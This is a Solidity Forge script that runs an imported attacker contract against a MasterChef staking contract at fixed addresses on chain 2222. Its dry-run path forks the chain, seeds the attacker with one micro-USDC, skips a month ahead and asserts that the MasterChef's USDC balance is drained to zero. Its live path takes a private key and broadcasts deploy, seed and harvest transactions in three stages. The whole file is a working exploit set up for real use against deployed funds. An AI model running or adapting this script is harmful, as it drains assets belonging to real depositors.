// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "../src/CatsApesAttacker.sol";

interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function envOr(string calldata, uint256) external view returns (uint256);
    function envUint(string calldata) external view returns (uint256);
    function envString(string calldata) external view returns (string memory);
    function envAddress(string calldata) external view returns (address);
    function startBroadcast(uint256) external;
    function stopBroadcast() external;
    function warp(uint256) external;
    function store(address, bytes32, bytes32) external;
}

/// Separate simulation actor so the Forge script never relies on its ephemeral address(this).
contract CatsApesDryActor {
    address constant MULTIUSDC = 0xfA9343C3897324496A05fC75abeD6bAC29f8A40f;
    address public attacker;

    function deployAndSeed() external {
        CatsApesAttacker a = new CatsApesAttacker(); // owner = this actor
        attacker = address(a);
        IERC20Min(MULTIUSDC).approve(address(a), 1);
        a.seed();
    }

    function harvest() external {
        CatsApesAttacker(payable(attacker)).harvest();
    }

    function usdcBalance() external view returns (uint256) {
        return IERC20Min(MULTIUSDC).balanceOf(address(this));
    }
}

contract ExecuteCatsApes {
    Vm internal constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address internal constant MASTERCHEF = 0x85602B00C9bd973B1Afb66EC140A62480CF812d3;
    address internal constant MULTIUSDC = 0xfA9343C3897324496A05fC75abeD6bAC29f8A40f;
    address internal constant PAIR = 0x7a08708E06A118F2B22C9000A990155bdEdC31d1;
    uint256 internal constant PIN = 24178219;
    uint256 internal constant HARVEST_INTERVAL = 2678400;

    event Deployed(address attacker);
    event log_named_uint(string key, uint256 val);

    function run() external {
        uint256 dry = vm.envOr("DRY_RUN", uint256(1));
        if (dry == 1) {
            _dryRun();
            return;
        }
        require(block.chainid == 2222, "ABORT: chain id != 2222");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        require(pk != 0, "ABORT: PRIVATE_KEY unset");
        uint256 stage = vm.envUint("STAGE");
        if (stage == 1) {
            vm.startBroadcast(pk);
            CatsApesAttacker a = new CatsApesAttacker();
            vm.stopBroadcast();
            emit Deployed(address(a));
        } else if (stage == 2) {
            address a = vm.envAddress("ATTACKER");
            require(a != address(0), "ABORT: ATTACKER unset");
            vm.startBroadcast(pk);
            IERC20Min(MULTIUSDC).approve(a, 1);
            CatsApesAttacker(payable(a)).seed();
            vm.stopBroadcast();
        } else if (stage == 3) {
            address a = vm.envAddress("ATTACKER");
            require(a != address(0), "ABORT: ATTACKER unset");
            vm.startBroadcast(pk);
            CatsApesAttacker(payable(a)).harvest();
            vm.stopBroadcast();
        } else {
            revert("ABORT: STAGE must be 1, 2 or 3");
        }
    }

    function _dryRun() internal {
        uint256 forkBlock = vm.envOr("FORK_BLOCK", PIN);
        vm.createSelectFork(vm.envString("RPC_URL"), forkBlock);
        uint256 t0 = block.timestamp;
        uint256 mcBal = IERC20Min(MULTIUSDC).balanceOf(MASTERCHEF);
        require(mcBal > 0, "ABORT: MasterChef USDC balance zero");
        CatsApesDryActor actor = new CatsApesDryActor();
        // Fund the Simulation actor with 1 micro-USDC via balance slot 2 of the Multichain USDC token.
        bytes32 balSlot = keccak256(abi.encode(address(actor), uint256(2)));
        vm.store(MULTIUSDC, balSlot, bytes32(uint256(1)));
        actor.deployAndSeed();
        vm.warp(t0 + HARVEST_INTERVAL);
        actor.harvest();
        uint256 got = actor.usdcBalance();
        uint256 mcAfter = IERC20Min(MULTIUSDC).balanceOf(MASTERCHEF);
        emit log_named_uint("fork_block", forkBlock);
        emit log_named_uint("masterchef_usdc_before", mcBal);
        emit log_named_uint("attacker_payout_usdc_units", got);
        emit log_named_uint("masterchef_usdc_after", mcAfter);
        require(got > 51_000_000, "ABORT: payout below expectation");
        require(mcAfter == 0, "ABORT: MasterChef not drained in simulation");
    }
}
